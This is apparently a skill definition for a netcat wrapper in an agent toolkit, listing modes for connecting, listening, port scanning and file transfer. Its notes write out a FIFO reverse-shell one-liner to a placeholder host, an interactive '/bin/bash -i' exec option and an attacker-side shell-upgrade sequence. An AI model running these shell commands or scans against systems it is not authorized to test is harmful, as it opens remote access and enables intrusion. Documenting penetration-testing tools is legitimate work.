---
name: netcat
description: "TCP/UDP swiss-army-knife — connect, listen, port-scan, file transfer, banner grab, TLS probe, reverse/bind shells (via ncat)"
requires: {}
requires_approval: true
requires_root: conditional
category: tools
---

Use netcat for raw TCP/UDP I/O, listeners, port scans, file transfer, banner grabs, TLS probes, and reverse/bind shells.

The handler auto-detects the installed variant (`ncat` > `nc.openbsd` > `nc.traditional`) and selects the right binary per mode. Command execution (`-e`/`-c`) and `--ssl` require **ncat** — the handler will return an error if you request those under OpenBSD nc.

## Elevation
- port < 1024

## Parameters
- `mode` (required, string) — one of: `connect`, `listen`, `send-file`, `recv-file`, `port-scan`
- `target` (optional, string) — target IP/hostname (required for `connect`, `send-file`, `port-scan`)
- `port` (optional, integer) — TCP/UDP port 1-65535 (required for `connect`, `listen`, `send-file`, `recv-file`)
- `port_range` (optional, string) — port spec for `port-scan` mode, e.g. `20-30`, `22,80,443`, `1-1024`
- `command` (optional, string) — command to exec on connect (`-e`); requires ncat. e.g. `/bin/bash -i`
- `file_path` (optional, string) — file path for `send-file`/`recv-file`
- `input_data` (optional, string) — string to write to stdin of the nc process (banner grabs, HTTP requests)
- `keep_open` (optional, boolean, default: false) — keep listener open after disconnect (`-k`)
- `udp` (optional, boolean, default: false) — UDP instead of TCP (`-u`)
- `ipv4` (optional, boolean, default: false) — force IPv4 (`-4`)
- `ipv6` (optional, boolean, default: false) — force IPv6 (`-6`)
- `source_address` (optional, string) — bind source address (`-s`)
- `source_port` (optional, integer) — bind source port (`-p`)
- `zero_io` (optional, boolean, default: false) — zero-I/O scan flag (`-z`); auto-set in `port-scan` mode
- `randomize` (optional, boolean, default: false) — randomize port order during scan (`-r`)
- `interval` (optional, number) — seconds between lines sent (`-i`)
- `shutdown_on_eof` (optional, boolean, default: false) — half-close socket on stdin EOF (`-N`)
- `wait_timeout` (optional, integer) — nc-native connect/idle timeout in seconds (`-w`)
- `proxy` (optional, string) — proxy host[:port] (`-x`)
- `proxy_protocol` (optional, string) — `4`, `5`, or `connect` (`-X`)
- `tls` (optional, boolean, default: false) — TLS connect/listen (`-c` openbsd / `--ssl` ncat)
- `tls_cert` (optional, string) — TLS cert file (`-C` openbsd / `--ssl-cert` ncat)
- `tls_key` (optional, string) — TLS key file (`-K` openbsd / `--ssl-key` ncat)
- `tls_verify_name` (optional, string) — expected peer cert name (`-e` openbsd TLS verify; mutually exclusive with `command`)
- `unix_socket` (optional, boolean, default: false) — use AF_UNIX (`-U`); `target` is the socket path
- `ttl` (optional, integer) — set IP TTL (`-M`)
- `min_ttl` (optional, integer) — minimum acceptable inbound TTL (`-m`)
- `socket_debug` (optional, boolean, default: false) — `SO_DEBUG` socket flag (`-D`)
- `tcp_md5` (optional, string) — RFC 2385 TCP MD5 password (`-S`)
- `telnet` (optional, boolean, default: false) — answer telnet negotiation (`-t`)
- `verbose` (optional, boolean, default: false) — verbose (`-v`)
- `extra_args` (optional, string) — extra raw flags appended (parsed via shlex)
- `timeout` (optional, integer, default: 30) — Python subprocess hard kill timeout (seconds); distinct from `wait_timeout`. Use a large value for listeners.

## Returns
Combined stdout/stderr of the nc process (truncated to 4000 chars with `... [truncated]` marker). For `port-scan`, a list of open ports parsed from nc -v output. Errors begin with `Error:`. Returns `OPENWAR_SUDO_NEEDED` if binding a privileged port (<1024) without root.

## Notes
- OpenBSD nc has no `-e`/`-c` shell-exec — handler auto-prefers `ncat` when `command` is set, errors if ncat is missing.
- For OpenBSD nc reverse shells without ncat, use a named FIFO: `mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <ip> <port> > /tmp/f`.
- Listeners block until a connection arrives or `timeout` fires. For long-lived listeners, increase `timeout` (e.g. 3600) or run via the background-jobs path.
- Shell upgrades: pair with `python3 -c 'import pty; pty.spawn("/bin/bash")'` then `stty raw -echo; fg` on the attacker side.
- Port scan: `mode=port-scan target=10.0.0.5 port_range=1-1024 wait_timeout=1 randomize=true`.
- Banner grab: `mode=connect target=host port=80 input_data="GET / HTTP/1.0\r\n\r\n" shutdown_on_eof=true wait_timeout=5`.
- TLS probe: `mode=connect target=host port=443 tls=true input_data="GET / HTTP/1.0\r\nHost: host\r\n\r\n"` (uses ncat `--ssl`).
- Binding ports <1024 returns `OPENWAR_SUDO_NEEDED` so the gateway prompts for sudo.

## See Also
- `nmap` skill for full port-scan workflows
- `socat` for richer relays and PTYs
